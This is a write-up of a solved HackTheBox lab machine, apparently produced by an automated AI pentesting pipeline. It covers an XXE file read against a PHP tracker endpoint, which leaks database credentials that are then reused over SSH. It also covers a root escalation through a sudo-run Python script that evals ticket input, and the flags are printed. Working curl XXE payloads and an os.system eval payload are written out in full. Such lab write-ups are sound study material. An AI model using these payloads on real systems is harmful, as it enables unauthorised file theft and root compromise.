# BountyHunter (HTB machine 359)

- **Difficulty** 40 (Easy), Linux
- **Started** 2026-11-27T03:02:02Z, IP `10.129.95.166`
- **ArTeX task** 91
- **User flag** `57cb144d913486421edcfafb8ee9c00d` — accepted
- **Root flag** `681ebe583c3619604d2fb5071973566a` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 59 blobs referencing `10.129.95.166`.
- ArTeX task `91`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — XXE in tracker_diRbPr00f314.php (unfiltered SimpleXML entity expansion on attacker-controlled base64 XML) allows arbitrary local file read, leaking DB credentials from db.php. (finding #179, `XXE`)
  - **high** — sudo NOPASSWD /opt/skytrain_inc/ticketValidator.py eval()s an attacker-controlled ticket line, allowing development user to execute code as root. (finding #180, `OS Command Injection / Unsafe eval (privilege escalation)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.95.166 (host bountyhunter), HTTP service on port 80 (Apache/2.4.41 (Ubuntu)), assets 1227 / 1234. (finding #179)
- Endpoint: http://10.129.95.166/tracker_diRbPr00f314.php (POST). (finding #179)
- Parameter: data — client-supplied base64 of an XML document. (finding #179)
- Related endpoint: /log_submit.php (front-end reporting UI that supplies the base64 XML; its inline JS shows the exact data contract). (finding #179)
- Secrets exposed: /var/www/html/db.php ($dbserver, $dbname, $dbusername, $dbpassword), /etc/passwd. (finding #179)
- Versions: PHP/Apache as above; PHP version not fingerprinted (unverified). (finding #179)
- Host: bountyhunter / 10.129.95.166 (asset id 1227, Ubuntu, Apache/2.4.41 + PHP on 80, OpenSSH on 22 — asset id 1232). (finding #180)
- Interface: local privileged command sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py granted via the sudoers entry (root) NOPASSWD: /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py to user development. (finding #180)
- Parameter: the whole line following __Ticket Code:__ in the .md ticket file whose path is typed into the script's input() prompt. (finding #180)
- Version: "Skytrain Inc Ticket Validation System 0.1", Python 3.8, script owned by root, mode -r-xr--r--. (finding #180)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #179 (high, `XXE`) — XXE in tracker_diRbPr00f314.php (unfiltered SimpleXML entity expansion on attacker-controlled base64 XML) allows arbitrary local file read, leaking DB credentials from db.php.**
- **Enumeration / affected scope:** (1) Asset: 10.129.95.166 (host bountyhunter), HTTP service on port 80 (Apache/2.4.41 (Ubuntu)), assets 1227 / 1234. (2) Endpoint: http://10.129.95.166/tracker_diRbPr00f314.php (POST). (3) Parameter: data — client-supplied base64 of an XML document. (4) Related endpoint: /log_submit.php (front-end reporting UI that supplies the base64 XML; its inline JS shows the exact data contract). (5) Secrets exposed: /var/www/html/db.php ($dbserver, $dbname, $dbusername, $dbpassword), /etc/passwd. (6) Versions: PHP/Apache as above; PHP version not fingerprinted (unverified).
- **Attack path:** POST /tracker_diRbPr00f314.php on BountyHunter (10.129.95.166) base64-decodes the data parameter into an XML document and parses it with entity substitution enabled, so an attacker-supplied <!ENTITY ... SYSTEM "file://..."> is expanded and its contents are echoed back in the HTML "bug report preview" table — giving an in-band arbitrary local file read as the www-data web user. The primitive was used to read db.php, which leaks the database credentials admin / <password omitted>; those credentials also authenticated over SSH as the development user, providing initial foothold on the box.
- **Key reproduction steps:** (1) Build the XML document containing an external entity pointing at the target file. (2) Base64-encode the XML and POST it as the data form field to the tracker endpoint. (3) Read the returned HTML table — the Title: cell contains the file contents. XML='<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE bugreport [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]> <bugreport><title>&xxe;</title><cwe>a</cwe><cvss>b</cvss><reward>c</reward></bugreport>' PAYLOAD=$(printf '%s' "$XML" | base64 -w0) curl -s --noproxy '*' \ http://10.129.95.166/tracker_diRbPr00f314.php For a PHP file, wrap the target in the base64 filter so the file is returned instead of executed, then base64-decode the Title cell: XML='<?xml version="1.0"?> <!DOCTYPE bugreport [ <!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/db.php"> ]> <bugreport><title>&x;</title><cwe>a</cwe><cvss>b</cvss><reward>c</reward></bugreport>' curl -s --noproxy '*' --data-urlencode "data=$(printf '%s' "$XML" | base64 -w0)" \ http://10.129.95.166/tracker_diRbPr00f314.php \ | grep -A1 'Title:' | tail -1 | base64 -d (4) Use the recovered password for the host account: ssh development@10.129.95.166 (password <password omitted>) — confirmed to succeed.
- **Outcome / measured impact:** Attempt | Result | --- | --- | file:///etc/passwd | Full file returned — all 34 account entries, including root:x:0:0 and development:x:1000:1000 (1/1 successful) | php://filter/convert.base64-encode/resource=/var/www/html/db.php (needed to bypass PHP execution) | Full source returned, containing 1 plaintext credential pair: $dbusername = "admin" / $dbpassword = <redacted> (1/1 successful) | Reuse of that credential over SSH (port 22) as development | Authentication succeeded; id → uid=1000(development), hostname → bountyhunter, user.txt read | Overall: 2 of 2 file-read payloads succeeded (100%), 2 distinct files read outside the web root's intended exposure, and the extracted secret produced a valid system login. Defense in place: none observed — no entity filtering, no allowlist, no authentication on the endpoint. Proof basis: executed live against 10.129.95.166 on 2026-11-27. Not measured: whether files readable only by root (e.g. /etc/shadow) are reachable — not attempted, so it is unverified; the web user context (www-data per /etc/passwd) makes it unlikely.

**Finding #180 (high, `OS Command Injection / Unsafe eval (privilege escalation)`) — sudo NOPASSWD /opt/skytrain_inc/ticketValidator.py eval()s an attacker-controlled ticket line, allowing development user to execute code as root.**
- **Enumeration / affected scope:** (1) Host: bountyhunter / 10.129.95.166 (asset id 1227, Ubuntu, Apache/2.4.41 + PHP on 80, OpenSSH on 22 — asset id 1232). (2) Interface: local privileged command sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py granted via the sudoers entry (root) NOPASSWD: /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py to user development. (3) Parameter: the whole line following __Ticket Code:__ in the .md ticket file whose path is typed into the script's input() prompt. (4) Version: "Skytrain Inc Ticket Validation System 0.1", Python 3.8, script owned by root, mode -r-xr--r--.
- **Attack path:** The root-owned support tool /opt/skytrain_inc/ticketValidator.py ("Skytrain Inc Ticket Validation System 0.1") passes the attacker-controlled "ticket code" line of a .md ticket straight into Python's eval(). Because a sudoers rule lets the unprivileged user development run this script as root without a password, any content the user writes into the ticket file is evaluated with root privileges, giving full root-level code execution on the BountyHunter host.
- **Key reproduction steps:** (1) Confirm the sudo rule: # (root) NOPASSWD: /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py (2) Confirm the vulnerable code path in the script: cat /opt/skytrain_inc/ticketValidator.py # ... # ticketCode = x.replace("", "").split("+")[0] # if int(ticketCode) % 7 == 4: # validationNumber = eval(x.replace("", "")) (3) Create a ticket file whose 4th line (the line right after __Ticket Code:__) starts with and whose first +-separated field is 4 (so 4 % 7 == 4): printf '%s\n' \ '# Skytrain Inc' \ '## Ticket to root' \ '__Ticket Code:__' \ "4+__import__('os').system('cp /root/root.txt /tmp/r.txt; chmod 666 /tmp/r.txt')" \ > /home/development/ticket.md (4) Run the validator under sudo, feeding the path through stdin (as main() reads it with input()): echo /home/development/ticket.md | sudo /usr/bin/python3.8 /opt/skytrain_inc/ticketValidator.py Observed output: Destination: root then Invalid ticket. — the eval() has already executed the os.system() call before the returned value (4 + 0 = 4, not > 100) fails the check. (5) Read the exfiltrated root flag: # <hex omitted>
- **Outcome / measured impact:** Executed live, 1 crafted ticket payload of 1 attempted (the evaluation logic only reaches eval() when the first numeric field of the ticket line satisfies int(field) % 7 == 4; 4 satisfies it, so no payload iteration was needed). The payload ran as root through sudo, copied the root-only /root/root.txt to /tmp/r.txt and set mode 0666; reading it returned <hex omitted> (the root flag). Independently, ls -la /root/root.txt executed as development returned Permission denied, confirming the copy genuinely bypassed root-only file permissions rather than reading a world-readable copy. The same session also yielded user.txt = <hex omitted>. No defense (validation, sandboxing, privilege drop) blocked the payload; the only validation performed — int(...) % 7 == 4 — is trivially satisfied.

### Privilege escalation

- **Finding #179 (high) — XXE in tracker_diRbPr00f314.php (unfiltered SimpleXML entity expansion on attacker-controlled base64 XML) allows arbitrary local file read, leaking DB credentials from db.php.:** POST /tracker_diRbPr00f314.php on BountyHunter (10.129.95.166) base64-decodes the data parameter into an XML document and parses it with entity substitution enabled, so an attacker-supplied <!ENTITY ... SYSTEM "file://..."> is expanded and its contents are echoed back in the HTML "bug report preview" table — giving an in-band arbitrary local file read as the www-data web user. The primitive was used to read db.php, which leaks the database credentials admin / <password omitted>; those credentials also authenticated over SSH as the development user, providing initial foothold on the box.
- **Finding #180 (high) — sudo NOPASSWD /opt/skytrain_inc/ticketValidator.py eval()s an attacker-controlled ticket line, allowing development user to execute code as root.:** The root-owned support tool /opt/skytrain_inc/ticketValidator.py ("Skytrain Inc Ticket Validation System 0.1") passes the attacker-controlled "ticket code" line of a .md ticket straight into Python's eval(). Because a sudoers rule lets the unprivileged user development run this script as root without a password, any content the user writes into the ticket file is evaluated with root privileges, giving full root-level code execution on the BountyHunter host.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 359).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=91` has status `done`, completed `2026-11-27T03:06:29.204948+00:00`.
- Findings recorded for this task: 2 (finding IDs #179, #180).

### Source references

- Queue entry: `notes/queue.json` (id 359, slug `bountyhunter-359`, state `solved`, retired `true`).
- Task record: `data/tasks/91/` (15 files; task name `HTB BountyHunter (10.129.95.166)`).
- Local ARTEX task DB findings: #179, #180.
- Captured transcripts: `data/transcripts/conv-180.jsonl`, `data/transcripts/conv-181.jsonl`, `data/transcripts/exp91-planner.jsonl`, `data/transcripts/exp91-worker-i1194.jsonl`, `data/transcripts/exp91-worker-i1200.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 59 blobs referencing `10.129.95.166`.
- Historical ARTEX run log: `.work/logs/box-359.log` (main checkout).
